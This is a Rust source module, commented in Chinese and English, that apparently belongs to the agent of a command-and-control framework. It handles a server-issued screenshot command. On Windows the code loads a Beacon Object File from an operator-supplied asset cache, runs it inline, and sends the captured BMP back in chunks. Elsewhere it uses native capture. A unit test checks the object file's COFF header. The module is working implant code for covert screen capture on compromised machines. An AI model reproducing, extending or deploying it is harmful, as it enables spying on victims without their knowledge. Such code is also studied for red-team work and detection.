//! 2510 截图 handler。

use red_cell_common::demon::DemonCommand;
use tracing::warn;

use super::chunk_bof::run_once;
use super::{DispatchResult, Response, error_output_response};
#[cfg(any(not(windows), test))]
use super::{write_bytes_le, write_u32_le};

// ─── 2510 截图 BOF ─────────────────────────────────────────────────────────

/// 2510 截图 BOF 的 COFF 目标文件，编译自 `bofs/screenshot/screenshot.c`。
///
/// 仅测试构建直接读取 `.o` 校验 COFF 头；生产构建从 master 下发的资产缓存取。
#[cfg(test)]
static SCREENSHOT_BOF_OBJECT: std::sync::LazyLock<Vec<u8>> =
    std::sync::LazyLock::new(|| include_bytes!("../../bofs/screenshot/screenshot.o").to_vec());

// ─── COMMAND_SCREENSHOT (2510) ──────────────────────────────────────────────

/// Handle a `CommandScreenshot` task: capture the screen and return BMP bytes.
///
/// The screenshot command takes no arguments from the server.
///
/// 优先走 BOF（`bofs/screenshot/screenshot.c`）：BMP 头拼装和 GDI 调用放进
/// 可替换的 `.o`，结果经 `SlEmitChunk` 分片回传；失败直接返回错误，不回退原生实现。
///
/// Outgoing payload (LE): `[success: u32][image_len: u32][image_bytes…]`
///
/// On success, `success = 1` and `image_bytes` contains a 24-bit BMP file.
/// On failure (unsupported platform or GDI error), `success = 0`.
pub(super) fn handle_screenshot(request_id: u32, memory_alloc: u32) -> DispatchResult {
    #[cfg(windows)]
    {
        run_screenshot_bof(request_id, memory_alloc)
    }

    #[cfg(not(windows))]
    {
        let _ = (request_id, memory_alloc);
        native_screenshot_result()
    }
}

/// 原生抓屏回包：`[success u32 LE][image_len u32 LE][BMP]`。
///
/// BOF 路径不可用时由 [`handle_screenshot`] 调用；单测也直接调它来校验原生
/// 回包格式，避免依赖 BOF 是否可用。
#[cfg(any(not(windows), test))]
pub(super) fn native_screenshot_result() -> DispatchResult {
    let bmp = crate::platform::capture_screenshot();
    let mut out = Vec::new();
    match bmp {
        Some(data) if !data.is_empty() => {
            write_u32_le(&mut out, 1); // success
            write_bytes_le(&mut out, &data);
        }
        _ => {
            write_u32_le(&mut out, 0); // failure
        }
    }
    DispatchResult::Respond(Response::new(DemonCommand::CommandScreenshot, out))
}

/// 用 BOF 抓一次屏。
///
/// 失败（加载器缺失、符号没解析、异常、零分片）直接返回错误，不再回落原生抓屏。
#[cfg(windows)]
fn run_screenshot_bof(request_id: u32, memory_alloc: u32) -> DispatchResult {
    let object = match super::asset::object("screenshot") {
        Ok(object) => object,
        Err(message) => {
            warn!(%message, "Screenshot: BOF asset unavailable");
            return error_output_response(&format!("Screenshot: BOF asset unavailable: {message}"));
        }
    };
    match run_once(&object, &[], request_id, memory_alloc) {
        Ok(chunks) => DispatchResult::MultiRespond(
            chunks
                .into_iter()
                .map(|payload| Response::new(DemonCommand::CommandInlineExecute, payload))
                .collect(),
        ),
        Err(message) => {
            warn!(%message, "CommandScreenshot: 内联执行失败");
            error_output_response(&format!("CommandScreenshot: 内联执行失败：{message}"))
        }
    }
}

// ─── BOF 结构测试 ────────────────────────────────────────────────────────────

#[cfg(all(test, windows))]
mod bof_tests {
    use super::SCREENSHOT_BOF_OBJECT;

    /// COFF 头：机种必须是 x86-64（0x8664），节数不能为 0。
    ///
    /// 防的是误提交 ELF / PE 可执行文件或空文件；重新生成请用
    /// `bofs/build-bof.ps1`。
    #[test]
    fn screenshot_bof_is_x64_coff() {
        assert!(SCREENSHOT_BOF_OBJECT.len() > 20, "BOF 目标文件过短");
        let machine = u16::from_le_bytes([SCREENSHOT_BOF_OBJECT[0], SCREENSHOT_BOF_OBJECT[1]]);
        let sections = u16::from_le_bytes([SCREENSHOT_BOF_OBJECT[2], SCREENSHOT_BOF_OBJECT[3]]);
        assert_eq!(machine, 0x8664, "BOF 必须是 x86-64 COFF");
        assert!(sections > 0, "BOF 至少要有一个节");
    }
}
